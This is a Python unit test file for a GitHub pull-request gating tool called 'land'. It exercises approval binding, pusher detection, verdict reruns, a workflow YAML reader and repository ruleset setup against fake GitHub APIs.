    """read_facts, rerun_verdicts, and main against a fake GitHub."""

    def test_read_facts_binds_each_approval_to_its_commits_change_id(self):
        reviews = [{"user": {"login": "cychien"}, "state": "APPROVED", "commit_id": OLD},
                   {"user": {"login": "someone"}, "state": "COMMENTED", "commit_id": HEAD}]
        f, r = policy.read_facts(FakeApi(runner_routes(reviews)), "o/r", 5, PAYLOAD)
        self.assertEqual((f.approvals, f.change_id, f.head_pushed_by, f.files, r.design),
                         ((policy.Approval("cychien", OLD, frozenset({policy.change_id(DIFF)})),),
                          policy.change_id(DIFF), "cychien-land[bot]",
                          ("design/theme.css",), ("design/**",)))
        self.assertTrue(policy.verdict(f, r).ok)

    def test_a_later_changes_requested_or_dismissal_replaces_an_approval(self):
        for later in ("CHANGES_REQUESTED", "DISMISSED"):
            reviews = [{"user": {"login": "cychien"}, "state": "APPROVED", "commit_id": HEAD},
                       {"user": {"login": "cychien"}, "state": later, "commit_id": HEAD}]
            f, r = policy.read_facts(FakeApi(runner_routes(reviews)), "o/r", 5, PAYLOAD)
            self.assertEqual(f.approvals, ())
            self.assertFalse(policy.verdict(f, r).ok)

    def test_the_pusher_comes_from_the_activity_log_not_the_events_sender(self):
        owner_event = {**PAYLOAD, "sender": {"login": "cychien"}}
        gate = ("design/theme.css", ".github/land.json")
        routes = runner_routes(files=gate, author="cychien")
        routes.append((r"GET repos/o/r/contents/\.github/land\.json\?ref=a{40}", (200, CONFIG)))
        f, r = policy.read_facts(FakeApi(routes), "o/r", 5, owner_event)
        self.assertEqual((f.author, f.head_pushed_by, policy.verdict(f, r).ok), ("cychien", "cychien-land[bot]", False))
        cases = [
            (dict(pushes=[("cychien", HEAD, "push"), ("cychien-land[bot]", OLD, "branch_creation")]), "cychien"),
            (dict(pushes=[("cychien-land[bot]", HEAD, "force_push"), ("cychien", HEAD, "push")]), None),
            (dict(pushes=[("cychien", HEAD, "branch_creation")], elsewhere=[("cychien-land[bot]", HEAD, "push")]), None),
            (dict(fork=True), None),
        ]
        for changes, pusher in cases:
            routes = runner_routes(files=gate, author="cychien", **changes)
            routes.append((r"GET repos/o/r/contents/\.github/land\.json\?ref=a{40}", (200, CONFIG)))
            api = FakeApi(routes)
            f, r = policy.read_facts(api, "o/r", 5, owner_event)
            self.assertEqual((f.head_pushed_by, policy.verdict(f, r).ok), (pusher, pusher == "cychien"), changes)
            if changes.get("fork"):
                self.assertEqual([c for c in api.calls if "activity" in c], [])

    def test_an_activity_log_github_cannot_serve_means_no_pusher_not_a_failed_verdict(self):
        routes = [(r"GET repos/o/r/activity\?.*", (503, '{"message": "unavailable"}'))] + runner_routes(files=("src/api.py",))
        f, r = policy.read_facts(FakeApi(routes), "o/r", 5, PAYLOAD)
        self.assertEqual((f.head_pushed_by, policy.verdict(f, r).ok), (None, True))

    def test_a_push_the_log_does_not_have_yet_is_asked_for_again_then_is_no_one(self):
        slept = []
        api = FakeApi(runner_routes(pushes=[]))
        self.assertIsNone(api.pusher("o/r", "f", HEAD, sleep=slept.append))
        self.assertEqual(slept, [policy.POLL_S] * (policy.PUSHER_ATTEMPTS - 1))

    def test_a_moved_head_or_short_file_list_is_refused(self):
        with self.assertRaisesRegex(RuntimeError, "stale head"):
            policy.read_facts(FakeApi(runner_routes(head=OLD)), "o/r", 5, PAYLOAD)
        routes = runner_routes()
        at = next(i for i, (pattern, _) in enumerate(routes) if pattern == r"GET repos/o/r/pulls/5")
        routes[at] = (routes[at][0], (200, {**routes[at][1][1], "changed_files": 3}))
        with self.assertRaisesRegex(RuntimeError, "listed 1 of 3"):
            policy.read_facts(FakeApi(routes), "o/r", 5, PAYLOAD)

    def test_rerun_verdicts_reruns_only_this_pull_requests_verdict_runs_for_this_head_after_they_finish(self):
        title = policy.run_name("pull_request_target", "opened", 5, 77, HEAD)
        runs = [{"id": 1, "display_title": title}, {"id": 2, "display_title": policy.run_name("pull_request_target", "opened", 6, 77, HEAD)},
                {"id": 3, "display_title": policy.run_name("pull_request_target", "labeled", 5, 77, HEAD)}]
        states = iter(["in_progress", "completed"])
        api = FakeApi([
            (r"GET repos/o/r/actions/workflows/land-policy\.yml/runs\?.*", (200, {"workflow_runs": runs})),
            (r"GET repos/o/r/actions/runs/1", lambda _: (200, {"status": next(states)})),
            (r"GET repos/o/r/pulls/5", (200, {"head": {"sha": HEAD}})),
            (r"POST repos/o/r/actions/runs/1/rerun", (201, {})),
        ])
        slept = []
        with contextlib.redirect_stdout(io.StringIO()) as out:
            self.assertEqual(policy.rerun_verdicts(api, "o/r", 5, 77, HEAD, sleep=slept.append), 1)
        self.assertEqual(out.getvalue(), "reran verdict run 1\n")
        self.assertEqual([c for c in api.calls if c.startswith("POST")], ["POST repos/o/r/actions/runs/1/rerun"])
        self.assertEqual(slept, [policy.POLL_S])

    def test_a_force_push_reruns_the_verdicts_of_the_prs_on_that_branch_whose_runs_started_before_it(self):
        pushed = {"ref": "refs/heads/land/86", "forced": True, "repository": {"pushed_at": 1796292000}}
        since = "2026-12-03T10:00:00Z"
        prs = [{"number": 5, "head": {"sha": HEAD, "repo": {"id": 77, "full_name": "o/r"}}},
               {"number": 6, "head": {"sha": OLD, "repo": {"id": 77, "full_name": "o/r"}}},
               {"number": 7, "head": {"sha": "c" * 40, "repo": {"id": 99, "full_name": "fork/r"}}}]
        started = {HEAD: "2026-12-03T10:00:00Z", OLD: "2026-12-03T10:00:01Z"}

        def runs(path):
            sha = re.search(r"head_sha=(\w+)", path).group(1)
            number = 5 if sha == HEAD else 6
            return 200, {"workflow_runs": [{"id": number, "display_title": policy.run_name("pull_request_target", "opened", number, 77, sha),
                                            "run_started_at": started[sha]}]}

        api = FakeApi([
            (r"GET repos/o/r/pulls\?state=open&base=land%2F86&per_page=100&page=1", (200, prs)),
            (r"GET repos/o/r/actions/workflows/land-policy\.yml/runs\?.*", runs),
            (r"GET repos/o/r/actions/runs/5", (200, {"status": "completed"})),
            (r"POST repos/o/r/actions/runs/5/rerun", (201, {})),
        ])
        self.assertEqual(time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(1796292000)), since)
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(policy.rerun_rewritten(api, "o/r", pushed), 1)
        self.assertEqual([c for c in api.calls if c.startswith("POST")], ["POST repos/o/r/actions/runs/5/rerun"])
        self.assertFalse(any("c" * 40 in c for c in api.calls))
        for quiet in ({**pushed, "forced": False}, {**pushed, "deleted": True}, {**pushed, "ref": "refs/tags/v1"}):
            api = FakeApi([])
            self.assertEqual(policy.rerun_rewritten(api, "o/r", quiet), 0)
            self.assertEqual(api.calls, [])

    def test_main_on_a_push_reruns_the_rewritten_branchs_verdicts(self):
        with tempfile.TemporaryDirectory() as tmp:
            event = pathlib.Path(tmp) / "event.json"
            event.write_text(json.dumps({"ref": "refs/heads/land/86", "forced": True, "repository": {"pushed_at": 1764756000}}))
            env = {"GITHUB_EVENT_PATH": str(event), "GITHUB_EVENT_NAME": "push", "GITHUB_REPOSITORY": "o/r"}
            api = FakeApi([(r"GET repos/o/r/pulls\?.*", (200, []))])
            with contextlib.redirect_stdout(io.StringIO()) as out:
                self.assertEqual(policy.main(env, api), 0)
            self.assertEqual(out.getvalue(), "reran 0 verdict run(s) on refs/heads/land/86\n")

    def test_main_fails_the_verdict_and_refreshes_on_every_other_event(self):
        with tempfile.TemporaryDirectory() as tmp:
            event = pathlib.Path(tmp) / "event.json"
            event.write_text(json.dumps(PAYLOAD))
            env = {"GITHUB_EVENT_PATH": str(event), "GITHUB_EVENT_NAME": "pull_request_target", "GITHUB_REPOSITORY": "o/r"}
            with contextlib.redirect_stdout(io.StringIO()) as out:
                self.assertEqual(policy.main(env, FakeApi(runner_routes())), 1)
                event.write_text(json.dumps({**PAYLOAD, "action": "labeled"}))
                api = FakeApi([(r"GET .*/runs\?.*", (200, {"workflow_runs": []}))])
                self.assertEqual(policy.main(env, api), 0)
                event.write_text(json.dumps({**PAYLOAD, "action": "labeled", "label": {"name": "land:no-preview"}}))
                waived = FakeApi([(r"GET .*/runs\?.*", (200, {"workflow_runs": []}))])
                self.assertEqual(policy.main(env, waived), 0)
                event.write_text(json.dumps(PAYLOAD))
                self.assertEqual(policy.main(env, FakeApi([])), 1)
            self.assertEqual(api.calls, [f"GET repos/o/r/actions/workflows/land-policy.yml/runs?event=pull_request_target&head_sha={HEAD}&per_page=100"])
            self.assertEqual(out.getvalue().split("\n"), [
                f"waits for cychien to approve {HEAD[:12]}", "design: design/theme.css", f"::notice title={policy.REVIEW_WANTED}::{HEAD}",
                f"reran 0 verdict run(s) for {HEAD[:12]}", f"reran 0 verdict run(s) for {HEAD[:12]}",
                "could not read the pull request: GET repos/o/r/pulls/5: HTTP 404", ""])


class Workflows(unittest.TestCase):
    def test_the_reader_takes_the_yaml_workflows_are_written_in(self):
        text = """name: ci  # a comment
on:
  pull_request:
    branches: [ main, 'release/**' ]
    paths-ignore:
      - "docs/**"
  push: {branches: [main]}
permissions: write-all
jobs:
  build:
    name: "Build #1"
    strategy:
      matrix: {os: [a, b]}
    steps:
      - uses: actions/checkout@v5
        with: { fetch-depth: 0 }
      - run: |
          echo "a: b" # kept
          npm test
      - run: npm ci &&
          npm test
  lint:
    permissions:
      checks: write
    steps:
    - run: echo hi
"""
        self.assertEqual(workflows.load(text), {
            "name": "ci",
            "on": {"pull_request": {"branches": ["main", "release/**"], "paths-ignore": ["docs/**"]}, "push": {"branches": ["main"]}},
            "permissions": "write-all",
            "jobs": {
                "build": {"name": "Build #1", "strategy": {"matrix": {"os": ["a", "b"]}},
                          "steps": [{"uses": "actions/checkout@v5", "with": {"fetch-depth": "0"}},
                                    {"run": 'echo "a: b" # kept\nnpm test\n'}, {"run": "npm ci && npm test"}]},
                "lint": {"permissions": {"checks": "write"}, "steps": [{"run": "echo hi"}]},
            },
        })

    def test_anchors_and_a_second_document_are_refused_not_guessed(self):
        for text in ("on: push\njobs: &j\n  a: {}\n", "on: push\n---\non: pull_request\n", "on: push\njobs:\n  a: *j\n"):
            with self.assertRaises(workflows.YamlError):
                workflows.load(text)

    def test_skips_prs_names_each_filter_that_can_skip_a_pull_request_into_the_default_branch(self):
        def why(on):
            return workflows.skips_prs(workflows.parse("w.yml", f"on:\n{on}\njobs:\n  t: {{}}\n"), "main")
        self.assertIsNone(why("  pull_request:"))
        self.assertIsNone(why("  pull_request:\n    branches: [main]"))
        self.assertIsNone(why("  pull_request:\n    branches: ['**']"))
        self.assertEqual(why("  pull_request:\n    paths: [src/**]"), "its pull_request trigger has a `paths` filter")
        self.assertEqual(why("  pull_request:\n    branches: [release]"), "its pull_request trigger has a `branches` filter that leaves out main")
        self.assertEqual(why("  pull_request:\n    branches: ['**', '!main']"), "its pull_request trigger has a `branches` filter that leaves out main")
        self.assertEqual(why("  pull_request:\n    branches-ignore: [main]"), "its pull_request trigger has a `branches-ignore` filter that leaves out main")
        self.assertEqual(why("  pull_request:\n    types: [opened]"), "its pull_request trigger has a `types` filter without opened and synchronize")
        self.assertEqual(why("  push:"), "it does not run on pull requests")

    def test_block_scalar_headers_take_an_indentation_indicator_on_either_side_of_the_chomp(self):
        for header in ("|2-", "|-2", ">2-", ">-2"):
            self.assertEqual(workflows.load(f"p:\n  checks: {header}\n    write\n"), {"p": {"checks": "write"}}, header)

    def test_block_scalars_follow_their_chomping_indicator(self):
        self.assertEqual(workflows.load("p:\n  checks: |-\n    write\n  statuses: >-\n    write\n"), {"p": {"checks": "write", "statuses": "write"}})
        self.assertEqual(workflows.load("a: |\n  x\n\n\nb: |+\n  y\n\nc: 1\n"), {"a": "x\n", "b": "y\n\n", "c": "1"})
        wf = workflows.parse("w.yml", "on: pull_request\njobs:\n  t:\n    permissions:\n      checks: |-\n        write\n")
        self.assertTrue(workflows.grants_write(workflows.effective_permissions(wf, wf.jobs[0]), "checks"))

    def test_branch_filters_use_githubs_pattern_syntax(self):
        cases = [("main", "mai[n]", True), ("main", "ma[x-z]n", False), ("main", "ma?in", True), ("min", "ma?in", True),
                 ("maaain", "ma+in", True), ("min", "ma+in", False), ("release/1", "release/*", True), ("release/1/2", "release/*", False),
                 ("feat/a/b", "feat/**", True), ("v10", "v[0-9]+", True), ("a.b", "a\\.b", True), ("axb", "a\\.b", False)]
        self.assertEqual([(n, p, workflows.filter_matches(n, p)) for n, p, _ in cases], cases)
        wf = workflows.parse("w.yml", "on:\n  pull_request:\n    branches-ignore: ['mai[n]']\njobs:\n  t: {}\n")
        self.assertEqual(workflows.skips_prs(wf, "main"), "its pull_request trigger has a `branches-ignore` filter that leaves out main")

    def test_check_names_follow_the_job_name_and_its_matrix(self):
        job = workflows.Job("build", "Build", True, None)
        self.assertEqual([workflows.produces(job, c) for c in ("Build", "Build (a)", "build", "Builder")], [True, True, False, False])
        self.assertTrue(workflows.produces(workflows.Job("test", None, False, None), "test"))
        self.assertFalse(workflows.produces(workflows.Job("t", "T ${{ matrix.x }}", True, None), "T a"))


def found(**changes):
    """The sandbox before setup: no config, no ruleset, settings done, ci.yml's `test` on every PR, the App installed."""
    base = setup.Found(
        repo=model.Repo("cychien", "land-sandbox"), default_branch="main", head="c" * 40, private=False, owner="cychien",
        paths=("README.md", "design/theme.css", "src/app.txt", ".github/workflows/ci.yml"), config_text=None,
        workflows=((".github/workflows/ci.yml", "name: ci\non:\n  pull_request:\n  push:\n    branches: [main]\njobs:\n  test:\n    runs-on: x\n"),),
        settings=setup.SETTINGS, actions=(("default_workflow_permissions", "write"), ("can_approve_pull_request_reviews", False)),
        ruleset=None, direct_push=True, setup_pr=None, labels=(), app=setup.AppStatus(True, "cychien-land[bot]", 424242),
        event_policy={**setup.EVENT_POLICY, "id": 4, "source_type": "Repository"})
    return dataclasses.replace(base, **changes)


CONFIGURED = model.RepoConfig(mode=model.RepoMode.GATED, design=("design/**",), checks=("test",), reviewers=("cychien",))


def as_github_returns(ruleset):
    """The ruleset as GitHub's GET answers it: an id, its own extra parameters, and the rules in its order."""
    rules = []
    for rule in copy.deepcopy(ruleset["rules"]):
        if rule["type"] == "pull_request":
            rule = {**rule, "parameters": {**rule["parameters"], "required_reviewers": [], "require_extra_approval_for_unattributed_changes": True}}
        rules.append(rule)
    return {**ruleset, "id": 9, "rules": list(reversed(rules)), "current_user_can_bypass": "never", "node_id": "RRS_x"}


def set_up(want, **changes):
    return found(**{"config_text": want.config.to_text(), "workflows": found().workflows + want.files[:2], "actions": want.actions,
                    "ruleset": as_github_returns(want.ruleset), "direct_push": False, "labels": want.labels, **changes})


class Setup(unittest.TestCase):
    """setup.diff, audit, and apply over literal Found and Desired."""

    def test_a_fresh_repository_gets_every_change_in_apply_order(self):
        want = setup.desired(CONFIGURED)
        self.assertEqual(setup.diff(found(settings=(("allow_auto_merge", False),) + setup.SETTINGS[1:]), want), (
            setup.Change("settings", "allow_auto_merge: false -> true"),
            setup.Change("actions", 'default_workflow_permissions: "write" -> "read"'),
            setup.Change("label", "create label land:parked"),
            setup.Change("label", "create label land:no-review"),
            setup.Change("label", "create label land:no-preview"),
            setup.Change("files", "commit .github/workflows/land-policy.yml, .github/workflows/land-refresh.yml and .github/land.json to main"),
            setup.Change("ruleset", "create ruleset land on main: required checks land/policy (GitHub Actions), test, up to date, "
                                    "squash only, resolved conversations, no deletion or force push, no bypass"),
        ))

    def test_a_public_repository_gets_the_land_actions_policy_and_a_private_one_none(self):
        want = setup.desired(CONFIGURED)
        events = [c for c in setup.diff(set_up(want, event_policy=None), want) if c.what == "events"]
        self.assertEqual(events, [setup.Change("events", "create Actions policy land: .github/workflows/land-policy.yml and "
                                                         ".github/workflows/land-refresh.yml may run on "
                                                         "check_run, pull_request_review, pull_request_target, push")])
        self.assertEqual([c for c in setup.diff(set_up(want, event_policy=None, private=True), want) if c.what == "events"], [])
        narrowed = {**setup.EVENT_POLICY, "id": 4, "rules": [{"type": "restrict_action_events", "parameters": {"allowed_events": ["push"]}}]}
        self.assertEqual([c.summary.split(":")[0] for c in setup.diff(set_up(want, event_policy=narrowed), want) if c.what == "events"],
                         ["update Actions policy land"])
        reordered = {**setup.EVENT_POLICY, "id": 4, "rules": [{"type": "restrict_action_events", "parameters": {"allowed_events": ["push", "pull_request_target", "check_run", "pull_request_review"]}}]}
        self.assertEqual([c for c in setup.diff(set_up(want, event_policy=reordered), want) if c.what == "events"], [])

    def test_the_policy_is_created_before_the_workflows_that_need_it_or_updated_in_place(self):
        want = setup.desired(CONFIGURED)
        for policy_now, call in ((None, ("POST", "repos/cychien/land-sandbox/actions/policies")),
                                 ({**setup.EVENT_POLICY, "id": 7, "enforcement": "disabled"}, ("PUT", "repos/cychien/land-sandbox/actions/policies/7"))):
            f = found(event_policy=policy_now)
            gh = FakeGh(f)
            setup.apply(gh, f, want, setup.diff(f, want), say=lambda _: None)
            at = [c[:2] for c in gh.calls].index(call)
            self.assertEqual(gh.calls[at][2], setup.EVENT_POLICY)
            self.assertLess(at, next(i for i, c in enumerate(gh.calls) if c[1].endswith("git/trees")))

    def test_a_set_up_repository_gets_no_change(self):
        want = setup.desired(CONFIGURED)
        self.assertEqual(setup.diff(set_up(want), want), ())
        reformatted = json.dumps(json.loads(want.config.to_text()), separators=(",", ":"))
        self.assertEqual(setup.diff(dataclasses.replace(set_up(want), config_text=reformatted), want), ())

    def test_the_ruleset_requires_the_configs_checks_and_land_policy_strict_squash_no_bypass(self):
        self.assertEqual(setup.ruleset(CONFIGURED), {
            "name": "land", "target": "branch", "enforcement": "active",
            "conditions": {"ref_name": {"include": ["~DEFAULT_BRANCH"], "exclude": []}},
            "bypass_actors": [],
            "rules": [
                {"type": "deletion"}, {"type": "non_fast_forward"},
                {"type": "pull_request", "parameters": {"required_approving_review_count": 0, "dismiss_stale_reviews_on_push": False,
                                                        "require_code_owner_review": False, "require_last_push_approval": False,
                                                        "required_review_thread_resolution": True, "allowed_merge_methods": ["squash"]}},
                {"type": "required_status_checks", "parameters": {
                    "strict_required_status_checks_policy": True, "do_not_enforce_on_create": False,
                    "required_status_checks": [{"context": "test"}, {"context": "land/policy", "integration_id": 15368}]}},
            ],
        })

    def test_a_loosened_ruleset_is_reported_field_by_field_and_restored(self):
        want = setup.desired(CONFIGURED)
        loose = as_github_returns(want.ruleset)
        loose["bypass_actors"] = [{"actor_id": 5, "actor_type": "RepositoryRole", "bypass_mode": "always"}]
        loose["enforcement"] = "disabled"
        for rule in loose["rules"]:
            if rule["type"] == "required_status_checks":
                rule["parameters"] = {**rule["parameters"], "strict_required_status_checks_policy": False, "required_status_checks": [{"context": "test"}]}
        self.assertEqual(setup.diff(dataclasses.replace(set_up(want), ruleset=loose), want), (setup.Change(
            "ruleset", "update ruleset land: enforcement: disabled -> active; bypass: RepositoryRole 5 (always) -> nobody; "
                       "required checks: test -> land/policy (GitHub Actions), test; must be up to date: off -> on"),))

    def test_an_update_keeps_rules_and_parameters_setup_does_not_own(self):
        want = setup.desired(CONFIGURED)
        extra = {"type": "required_signatures"}
        found_rs = as_github_returns(want.ruleset)
        found_rs["rules"].append(extra)
        body = setup.ruleset_body(want.ruleset, found_rs)
        self.assertIn(extra, body["rules"])
        pr = next(r for r in body["rules"] if r["type"] == "pull_request")["parameters"]
        self.assertEqual((pr["require_extra_approval_for_unattributed_changes"], pr["allowed_merge_methods"]), (True, ["squash"]))

    def test_the_ruleset_keeps_approvals_on_push_because_the_policy_binds_them_to_a_head(self):
        pr = next(r for r in setup.ruleset(CONFIGURED)["rules"] if r["type"] == "pull_request")
        self.assertIs(pr["parameters"]["dismiss_stale_reviews_on_push"], False)

    def test_a_first_install_behind_another_pull_request_ruleset_waits_to_require_land_policy(self):
        want = setup.desired(CONFIGURED)
        f = found(direct_push=False)
        self.assertEqual(setup.diff(f, want)[-1], setup.Change(
            "setup-pr", "open a pull request from land/setup with .github/workflows/land-policy.yml, .github/workflows/land-refresh.yml and .github/land.json, auto-merge armed"))
        self.assertEqual([c.what for c in setup.diff(f, want)], ["actions", "label", "label", "label", "setup-pr"])
        self.assertIn("the land ruleset waits for the setup pull request: it requires land/policy, which nothing reports until the "
                      "workflow is on main; run setup again once that pull request merges", setup.audit(f, want).notes)
        merged = found(direct_push=False, workflows=found().workflows + want.files[:2], config_text=want.config.to_text(), actions=want.actions,
                       labels=want.labels)
        self.assertEqual([c.what for c in setup.diff(merged, want)], ["ruleset"])
        disabled = {**as_github_returns(want.ruleset), "enforcement": "disabled"}
        self.assertEqual([c.what for c in setup.diff(dataclasses.replace(f, ruleset=disabled), want)], ["actions", "label", "label", "label", "setup-pr"])

    def test_a_required_check_keeps_the_source_the_owner_pinned_it_to(self):
        want = setup.desired(CONFIGURED)
        pinned_rs = as_github_returns(want.ruleset)
        for rule in pinned_rs["rules"]:
            if rule["type"] == "required_status_checks":
                rule["parameters"]["required_status_checks"] = [{"context": "test", "integration_id": 99}, {"context": "land/policy", "integration_id": 15368}]
        f = dataclasses.replace(set_up(want), ruleset=pinned_rs)
        self.assertEqual(setup.diff(f, want), ())
        loosened = dataclasses.replace(want, config=dataclasses.replace(CONFIGURED, checks=("test", "lint")))
        loosened = dataclasses.replace(loosened, ruleset=setup.ruleset(loosened.config), files=want.files[:2] + loosened.files[2:])
        gh = FakeGh(f)
        setup.apply(gh, f, loosened, setup.diff(f, loosened), say=lambda _: None)
        body = next(b for m, p, b in gh.calls if m == "PUT" and "rulesets" in p)
        checks = next(r for r in body["rules"] if r["type"] == "required_status_checks")["parameters"]["required_status_checks"]
        self.assertEqual(checks, [{"context": "test", "integration_id": 99}, {"context": "lint"}, {"context": "land/policy", "integration_id": 15368}])

    def test_an_update_builds_on_the_ruleset_as_it_is_when_applied_not_as_it_was_read(self):
        want = setup.desired(CONFIGURED)
        f = dataclasses.replace(set_up(want), ruleset={**as_github_returns(want.ruleset), "enforcement": "disabled"})
        fresh = copy.deepcopy(f.ruleset)
        for rule in fresh["rules"]:
            if rule["type"] == "required_status_checks":
                rule["parameters"]["required_status_checks"][0] = {"context": "test", "integration_id": 77}
        gh = FakeGh(f, current=fresh)
        setup.apply(gh, f, want, setup.diff(f, want), say=lambda _: None)
        body = next(b for m, p, b in gh.calls if m == "PUT" and "rulesets" in p)
        checks = next(r for r in body["rules"] if r["type"] == "required_status_checks")["parameters"]["required_status_checks"]
        self.assertEqual((body["enforcement"], checks), ("active", [{"context": "test", "integration_id": 77}, {"context": "land/policy", "integration_id": 15368}]))

    def test_a_refused_auto_merge_stops_setup_instead_of_counting_as_applied(self):
        want = setup.desired(CONFIGURED)
        f = found(direct_push=False, ruleset=as_github_returns(want.ruleset), actions=want.actions, labels=want.labels)
        gh = FakeGh(f, graphql={"data": None, "errors": [{"message": "Base branch was modified"}]})
        with self.assertRaisesRegex(setup.SetupError, "GitHub would not arm auto-merge on https://github.com/x/pull/3: Base branch was modified"):
            setup.apply(gh, f, want, setup.diff(f, want), say=lambda _: None)

    def test_a_setup_pull_request_github_could_merge_right_now_is_merged_at_the_head_it_holds(self):
        want = setup.desired(CONFIGURED)
        f = found(direct_push=False, ruleset=as_github_returns(want.ruleset), actions=want.actions, labels=want.labels)
        clean = {"data": None, "errors": [{"message": "Pull request Pull request is in clean status"}]}
        said = []
        gh = FakeGh(f, graphql=[clean, {"data": {"mergePullRequest": {"pullRequest": {"merged": True}}}}])
        setup.apply(gh, f, want, setup.diff(f, want), say=said.append)
        merge = [b for m, p, b in gh.calls if p == "graphql"][-1]
        self.assertEqual((merge["query"], merge["variables"]), (setup.MERGE, {"id": "PR_x", "head": "e" * 40}))
        self.assertEqual(said[-1], f"merged https://github.com/x/pull/3 at {'e' * 12}: GitHub could merge it right now, so it would not arm auto-merge")
        gh = FakeGh(f, graphql=[clean, {"data": None, "errors": [{"message": "Required status check land/policy is expected"}]}])
        with self.assertRaisesRegex(setup.SetupError, "refused to merge eeeeeeeeeeee: Required status check land/policy is expected"):
            setup.apply(gh, f, want, setup.diff(f, want), say=lambda _: None)

    def test_a_gated_repository_gets_its_workflow_and_config_through_an_owner_pull_request(self):
        want = setup.desired(dataclasses.replace(CONFIGURED, content=("content/**",)))
        gated = set_up(setup.desired(CONFIGURED))
        self.assertEqual(setup.diff(gated, want), (setup.Change(
            "setup-pr", "open a pull request from land/setup with .github/land.json, auto-merge armed"),))
        pending = setup.SetupPR(3, "https://github.com/cychien/land-sandbox/pull/3", "PR_x", want.files, armed=True)
        self.assertEqual(setup.diff(dataclasses.replace(gated, setup_pr=pending), want), ())
        self.assertEqual(setup.diff(dataclasses.replace(gated, setup_pr=dataclasses.replace(pending, armed=False)), want),
                         (setup.Change("setup-pr", "arm auto-merge on https://github.com/cychien/land-sandbox/pull/3"),))

    def test_no_change_ever_disables_the_ruleset(self):
        want = setup.desired(CONFIGURED)
        for f in (found(), set_up(want), dataclasses.replace(set_up(want), ruleset={**as_github_returns(want.ruleset), "enforcement": "evaluate"})):
            gh = FakeGh(f)
            setup.apply(gh, f, want, setup.diff(f, want), say=lambda _: None)
            for method, path, body in gh.calls:
                if "rulesets" in path and method in ("POST", "PUT"):
                    self.assertEqual((body["enforcement"], body["bypass_actors"]), ("active", []))
                self.assertNotEqual(method, "DELETE")

    def test_apply_runs_in_the_documented_order_and_commits_both_files_once(self):
        f = found(settings=(("allow_auto_merge", False),) + setup.SETTINGS[1:])
        want = setup.desired(CONFIGURED)
        gh = FakeGh(f)
        said = []
        setup.apply(gh, f, want, setup.diff(f, want), say=said.append)
        writes = [(m, p) for m, p, _ in gh.calls if m != "GET"]
        self.assertEqual(writes, [
            ("PATCH", "repos/cychien/land-sandbox"),
            ("PUT", "repos/cychien/land-sandbox/actions/permissions/workflow"),
            ("POST", "repos/cychien/land-sandbox/labels"),
            ("POST", "repos/cychien/land-sandbox/labels"),
            ("POST", "repos/cychien/land-sandbox/labels"),
            ("POST", "repos/cychien/land-sandbox/git/trees"),
            ("POST", "repos/cychien/land-sandbox/git/commits"),
            ("PATCH", "repos/cychien/land-sandbox/git/refs/heads/main"),
            ("POST", "repos/cychien/land-sandbox/rulesets"),
        ])
        tree = next(b for m, p, b in gh.calls if p.endswith("git/trees"))["tree"]
        self.assertEqual([(t["path"], t["content"]) for t in tree],
                         [(".github/workflows/land-policy.yml", setup.render_workflow(".github/workflows/land-policy.yml")),
                          (".github/workflows/land-refresh.yml", setup.render_workflow(".github/workflows/land-refresh.yml")),
                          (".github/land.json", want.config.to_text())])
        self.assertEqual(next(b for m, p, b in gh.calls if p.endswith("refs/heads/main")), {"sha": "d" * 40, "force": False})
        self.assertEqual(said[-1], "created ruleset land (id 9)")

    def test_a_refused_ruleset_on_a_private_repository_names_github_pro(self):
        f = found(private=True)
        want = setup.desired(CONFIGURED)
        gh = FakeGh(f, ruleset=(403, {"message": "Upgrade to GitHub Pro or make this repository public to enable this feature."}))
        with self.assertRaisesRegex(setup.SetupError, "need GitHub Pro"):
            setup.apply(gh, f, want, (setup.Change("ruleset", "create"),), say=lambda _: None)

    def test_audit_refuses_checks_writers_and_skippable_required_checks_and_notes_token_changes(self):
        wf = {
            ".github/workflows/annotate.yml": "on: pull_request\npermissions:\n  checks: write\njobs:\n  annotate: {}\n",
            ".github/workflows/lint.yml": "on:\n  pull_request:\n    paths: [src/**]\njobs:\n  lint: {}\n",
            ".github/workflows/release.yml": "on: push\njobs:\n  publish:\n    permissions:\n      contents: write\n",
            ".github/workflows/odd.yml": "on: push\njobs: &a\n  x: {}\n",
            ".github/workflows/land-policy.yml": "this is replaced: [",
        }
        f = found(workflows=tuple(wf.items()) + found().workflows)
        want = setup.desired(dataclasses.replace(CONFIGURED, checks=("test", "lint", "vercel", "land/policy")))
        self.assertEqual(setup.audit(f, want), setup.Audit(
            refusals=(
                "cannot read .github/workflows/odd.yml: anchors, aliases, and tags are not supported: '&a'; setup checks every workflow before it trusts land/policy",
                ".github/workflows/annotate.yml runs on pull requests and job `annotate` can write checks, so it could report a green land/policy; "
                "drop that permission or the pull request trigger",
                "`lint` may be skipped (.github/workflows/lint.yml: its pull_request trigger has a `paths` filter); a skipped required check stays "
                "pending and blocks the pull request, so remove the filter or leave `lint` out",
                "land/policy is land's own check; do not list it under checks",
            ),
            notes=(
                "no workflow here reports `vercel`; if another service does, it must report on every pull request, or each one waits forever",
                ".github/workflows/lint.yml: job `lint` declares no permissions, so the token goes from write to read; add a `permissions:` block to any job that writes",
                ".github/workflows/ci.yml: job `test` declares no permissions, so the token goes from write to read; add a `permissions:` block to any job that writes",
                ".github/workflows/release.yml: job `publish` can write contents; a push from it to main will be refused, because the ruleset has no bypass",
            ),
        ))

    def test_propose_reads_the_layout_and_the_checks(self):
        f = found(paths=("app/globals.css", "app/components/Nav.tsx", "app/components/ui/Button.tsx", "content/blog/a.mdx",
                         "src/server.ts", "node_modules/x/styles/a.css", "vercel.json"))
        self.assertEqual(setup.propose(f), setup.Proposal(design=("**/*.css", "app/components/**"), content=("content/**",),
                                                         checks=("test",), reviewers=("cychien",)))


    def test_a_gated_repository_updates_its_workflows_before_a_config_their_old_policy_would_refuse(self):
        old = setup.desired(CONFIGURED)
        want = setup.desired(dataclasses.replace(CONFIGURED, content=("articles/**",)))
        stale = set_up(old, workflows=found().workflows + tuple((path, "name: land-policy (older)\n") for path, _ in old.files[:2]))
        first = setup.staged(stale, want)
        self.assertEqual(first.held, CONFIGURED)
        self.assertEqual(setup.staged(stale, setup.desired(dataclasses.replace(want.config, checks=("lint",)))).ruleset, old.ruleset)
        self.assertEqual(dict(first.files)[".github/land.json"], stale.config_text)
        self.assertEqual(setup.diff(stale, first), (setup.Change(
            "setup-pr", "open a pull request from land/setup with .github/workflows/land-policy.yml and "
                        ".github/workflows/land-refresh.yml, auto-merge armed"),))
        self.assertIn(".github/land.json changes when you run this same setup line again, once the pull request with the new land workflows merges",
                      " ".join(setup.audit(stale, first).notes))
